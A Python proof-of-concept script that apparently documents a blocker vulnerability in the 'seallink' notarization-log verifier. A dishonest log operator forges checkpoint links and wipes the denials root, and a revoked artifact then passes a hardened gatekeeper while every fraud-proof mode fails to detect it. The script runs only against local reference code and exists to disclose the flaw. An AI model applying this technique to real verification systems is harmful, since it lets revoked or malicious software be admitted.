"""PoC-02 (BLOCKER): Dishonest log operator corrupts prev_checkpoint_id to wipe denials_root, bypass hardened Gatekeeper target: veto, admit on fresh & stateful verifiers, AND evade ALL 3 fraud modes (+ post-terminal continuation)."""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import _helpers as H
import seallink_ref as sl
import seallink_verifier as sv


def main() -> None:
    chain_d = H.make_chain()
    notary1 = H.register_actor(chain_d, "id/evil-notary", "en-owner", {"notary": H.kp("en-notary")})
    notary2 = H.register_actor(chain_d, "id/other-notary", "on-owner", {"notary": H.kp("on-notary")})

    log1 = H.LogBuilder(chain_d, notary1, "notary", label="evil-log1")
    log2 = H.LogBuilder(chain_d, notary2, "notary", label="other-log2")

    malware_digest = H.h32("malware-binary")
    malware_art = {"digest": malware_digest, "scheme": "sha256"}
    malware_tid = sl.artifact_target_id(malware_art)
    dk_target = f"target:{malware_tid}|*"

    # 1. At cp_1, notary1 legitimately revokes malware via target:<malware_tid>|*
    rev1 = log1.make_revocation(dk_target, state_seq=1)
    log1.denials_kv[dk_target] = sl.content_addr(rev1)
    cp1, tx1, bp1 = log1.append_checkpoint(height=749200, batch_entries=[(0x02, rev1)])
    kv1 = dict(log1.denials_kv)

    # Stateful verifier observes cp_1 and persists it in journal.log_heads!
    verifier = H.make_verifier()
    j_stateful = H.make_journal("poc02-stateful")
    res_cp1 = verifier.verify_log_checkpoint(cp1, tx1, sv.ChainView(chain_d), journal=j_stateful)
    assert res_cp1.verdict == "ADMIT", f"cp1 failed: {res_cp1}"
    assert j_stateful.log_heads[log1.log_id]["max_seq"] == 1

    # 2. Dishonest notary1 confirms cp_2 spending (tx1, 1) with FAKE prev_checkpoint_id,
    #    FAKE checkpoints_root, and WIPED denials_root = SMT_EMPTY_ROOT!
    fake_prev_oid = H.h32("fake-prev-oid-not-cp1")
    fake_leaf_1 = sl.ckpt_leaf(1, fake_prev_oid)
    cp2, tx2, _ = log1.append_checkpoint(
        height=749210,
        denials_kv_override={},
        prev_checkpoint_id_override=fake_prev_oid,
        checkpoints_root_override=fake_leaf_1.hex(),
    )
    # Fix log1's local ckpt_leaves so cp_3 chains cleanly from the fake leaf + real cp_2
    log1.ckpt_leaves[0] = fake_leaf_1
    cp3, tx3, _ = log1.append_checkpoint(height=749220, denials_kv_override={})

    # Meanwhile notary2 signs a passing notarization for malware
    act2 = H.make_notary_act(
        notary2, artifact_digest=malware_digest, claims=[{"claim_id": "audit/safe", "verdict": "pass"}],
        lifecycle="log_tracked", log_id=log2.log_id,
    )
    n2_cp1, n2_tx1, n2_bp1 = log2.append_checkpoint(height=749220, batch_entries=[(0x01, act2)])

    chain = sv.ChainView(chain_d)

    # 3A. Fresh verifier ADMITS cp_2 (before cp_3 spends vout 1) and cp_3!
    j_fresh = H.make_journal("poc02-fresh")
    assert verifier.verify_log_checkpoint(cp2, tx2, chain, is_head=False, journal=H.make_journal("poc02-f2")).verdict == "ADMIT"
    res_f3 = verifier.verify_log_checkpoint(cp3, tx3, chain, journal=j_fresh)
    assert res_f3.verdict == "ADMIT", f"Fresh verifier cp3: {res_f3}"

    # 3B. EVEN THE STATEFUL VERIFIER THAT ALREADY HAD cp_1 IN JOURNAL ADMITS cp_3 AND OVERWRITES log_heads!
    res_s3 = verifier.verify_log_checkpoint(cp3, tx3, chain, journal=j_stateful)
    print("Stateful verifier (had cp_1) verifying cp_3:", res_s3)
    assert res_s3.verdict == "ADMIT", f"Stateful verifier cp3 failed: {res_s3}"
    assert j_stateful.log_heads[log1.log_id]["max_seq"] == 3
    assert j_stateful.log_heads[log1.log_id]["denials_root"] == sl.SMT_EMPTY_ROOT

    # 3C. Hardened Gatekeeper ADMITS the previously target:-vetoed malware!
    gk_policy = {
        "allow_reinstatement": False,
        "mode": "hardened",
        "quorum_m": 1,
        "required_claims": ["audit/safe"],
        "trusted_notaries": [
            {"log_id": log1.log_id, "notary_pin": notary1["name_pin"]},
            {"log_id": log2.log_id, "notary_pin": notary2["name_pin"]},
        ],
    }
    ticket = {
        "absent_notary_proofs": [{
            "head_checkpoint": cp3,
            "head_checkpoint_txid": tx3,
            "log_id": log1.log_id,
            "target_smt_proof": sl.smt_prove({}, dk_target),
        }],
        "artifact_identity": malware_art,
        "genesis": H.GENESIS_MAIN,
        "network": "main",
        "notarizations": [{
            "act_smt_proof": sl.smt_prove({}, f"act:{sl.object_id(act2['payload'])}|*"),
            "batch_proof": n2_bp1[sl.log_entry_digest(0x01, sl.content_addr(act2))],
            "checkpoint": n2_cp1,
            "checkpoint_txid": n2_tx1,
            "notary_act": act2,
            "target_smt_proof": sl.smt_prove({}, dk_target),
        }],
        "target_sha256": malware_tid,
        "type": "seallink-ticket/1",
    }
    res_gk = verifier.verify_artifact_ticket(ticket, gk_policy, chain, journal=j_stateful)
    print("Hardened Gatekeeper verdict on wiped-veto malware:", res_gk)
    assert res_gk.verdict == "ADMIT", f"Expected ADMIT on wiped veto, got {res_gk}"

    # 4. NOW TRY ALL 3 FRAUD MODES — EVERY SINGLE ONE FAILS TO PROVE FRAUD!
    j_aud = H.make_journal("poc02-auditor")
    # Mode 2 (revocation_omission): cp_1 -> cp_2 (fake proof since cp_1 is NOT in cp_2.checkpoints_root!)
    m2 = {
        "batch_proof": bp1[sl.log_entry_digest(0x02, sl.content_addr(rev1))],
        "checkpoints_proof": {"hashes": [], "leaf_index": 0, "tree_size": 1},
        "cp_a": cp1, "cp_a_txid": tx1,
        "cp_b": cp2, "cp_b_txid": tx2,
        "fraud_mode": "revocation_omission",
        "genesis": H.GENESIS_MAIN, "genesis_seal_outpoint": log1.gen_op,
        "log_id": log1.log_id, "network": "main", "revocation": rev1, "role": "notary",
        "smt_proof": sl.smt_prove({}, dk_target),
        "type": "seallink-log-fraud/1",
    }
    r_m2 = verifier.verify_log_fraud(m2, chain, journal=j_aud)
    print("Mode 2 (revocation_omission cp_1->cp_2):", r_m2)
    assert r_m2.verdict == "REFUSE" and r_m2.refusal_code == "CHAIN_FRAME_INVALID"

    # Mode 3 (illegal_reversion): cp_1 -> cp_2 (deletion of rev1 to absent)
    m3 = {
        "checkpoints_proof": {"hashes": [], "leaf_index": 0, "tree_size": 1},
        "cp_a": cp1, "cp_a_txid": tx1,
        "cp_b": cp2, "cp_b_txid": tx2,
        "fraud_mode": "illegal_reversion",
        "genesis": H.GENESIS_MAIN, "genesis_seal_outpoint": log1.gen_op,
        "log_id": log1.log_id, "network": "main", "rec_a": rev1, "role": "notary",
        "smt_proof_a": sl.smt_prove(kv1, dk_target),
        "smt_proof_b": sl.smt_prove({}, dk_target),
        "type": "seallink-log-fraud/1",
    }
    r_m3 = verifier.verify_log_fraud(m3, chain, journal=j_aud)
    print("Mode 3 (illegal_reversion cp_1->cp_2):", r_m3)
    assert r_m3.verdict == "REFUSE" and r_m3.refusal_code == "CHAIN_FRAME_INVALID"

    # Mode 4 (invalid_checkpoint_chain): cp_1 -> cp_2 (fails because cp_2.prev_checkpoint_id != object_id(cp_1)!)
    m4_12 = {
        "cp_next": cp2, "cp_next_txid": tx2,
        "cp_prev": cp1, "cp_prev_txid": tx1,
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis": H.GENESIS_MAIN, "genesis_seal_outpoint": log1.gen_op,
        "log_id": log1.log_id, "network": "main", "peaks": [], "role": "notary",
        "type": "seallink-log-fraud/1",
    }
    r_m4_12 = verifier.verify_log_fraud(m4_12, chain, journal=j_aud)
    print("Mode 4 (invalid_checkpoint_chain cp_1->cp_2):", r_m4_12)
    assert r_m4_12.verdict == "REFUSE" and r_m4_12.refusal_code == "CHAIN_FRAME_INVALID"

    # Mode 4 (invalid_checkpoint_chain): cp_2 -> cp_3 (chains cleanly from cp_2!)
    m4_23 = {
        "cp_next": cp3, "cp_next_txid": tx3,
        "cp_prev": cp2, "cp_prev_txid": tx2,
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis": H.GENESIS_MAIN, "genesis_seal_outpoint": log1.gen_op,
        "log_id": log1.log_id, "network": "main", "peaks": [fake_leaf_1.hex()], "role": "notary",
        "type": "seallink-log-fraud/1",
    }
    r_m4_23 = verifier.verify_log_fraud(m4_23, chain, journal=j_aud)
    print("Mode 4 (invalid_checkpoint_chain cp_2->cp_3):", r_m4_23)
    assert r_m4_23.verdict == "REFUSE" and r_m4_23.refusal_code == "CHAIN_FRAME_INVALID"
    assert not j_aud.closures, "Zero closures recorded!"

    # Part B: Continuing a terminal=true handover checkpoint with same log_id ALSO admits on fresh verifier & evades Mode 4!
    chain_db = H.make_chain()
    nb = H.register_actor(chain_db, "id/term-notary", "tn-owner", {"notary": H.kp("tn-notary")})
    lb = H.LogBuilder(chain_db, nb, "notary", label="term-cont")
    t_cp1, t_tx1, _ = lb.append_checkpoint(height=749200, terminal=True, handover=True)
    t_cp2, t_tx2, _ = lb.append_checkpoint(height=749210, terminal=False)
    ch_b = sv.ChainView(chain_db)
    r_t2 = verifier.verify_log_checkpoint(t_cp2, t_tx2, ch_b, journal=H.make_journal("poc02-term"))
    print("Post-terminal continuation cp_2 on fresh verifier:", r_t2)
    assert r_t2.verdict == "ADMIT"
    m4_term = {
        "cp_next": t_cp2, "cp_next_txid": t_tx2,
        "cp_prev": t_cp1, "cp_prev_txid": t_tx1,
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis": H.GENESIS_MAIN, "genesis_seal_outpoint": lb.gen_op,
        "log_id": lb.log_id, "network": "main", "peaks": [], "role": "notary",
        "type": "seallink-log-fraud/1",
    }
    r_m4_term = verifier.verify_log_fraud(m4_term, ch_b, journal=H.make_journal("poc02-term-aud"))
    print("Mode 4 on post-terminal continuation cp_1(terminal)->cp_2:", r_m4_term)
    assert r_m4_term.verdict == "REFUSE" and r_m4_term.refusal_code == "CHAIN_FRAME_INVALID"

    print("POC-02 CONFIRMED: Dishonest operator wiped denials_root, bypassed hardened Gatekeeper, admitted on fresh & stateful verifiers, and evaded ALL 3 fraud modes!")


if __name__ == "__main__":
    main()
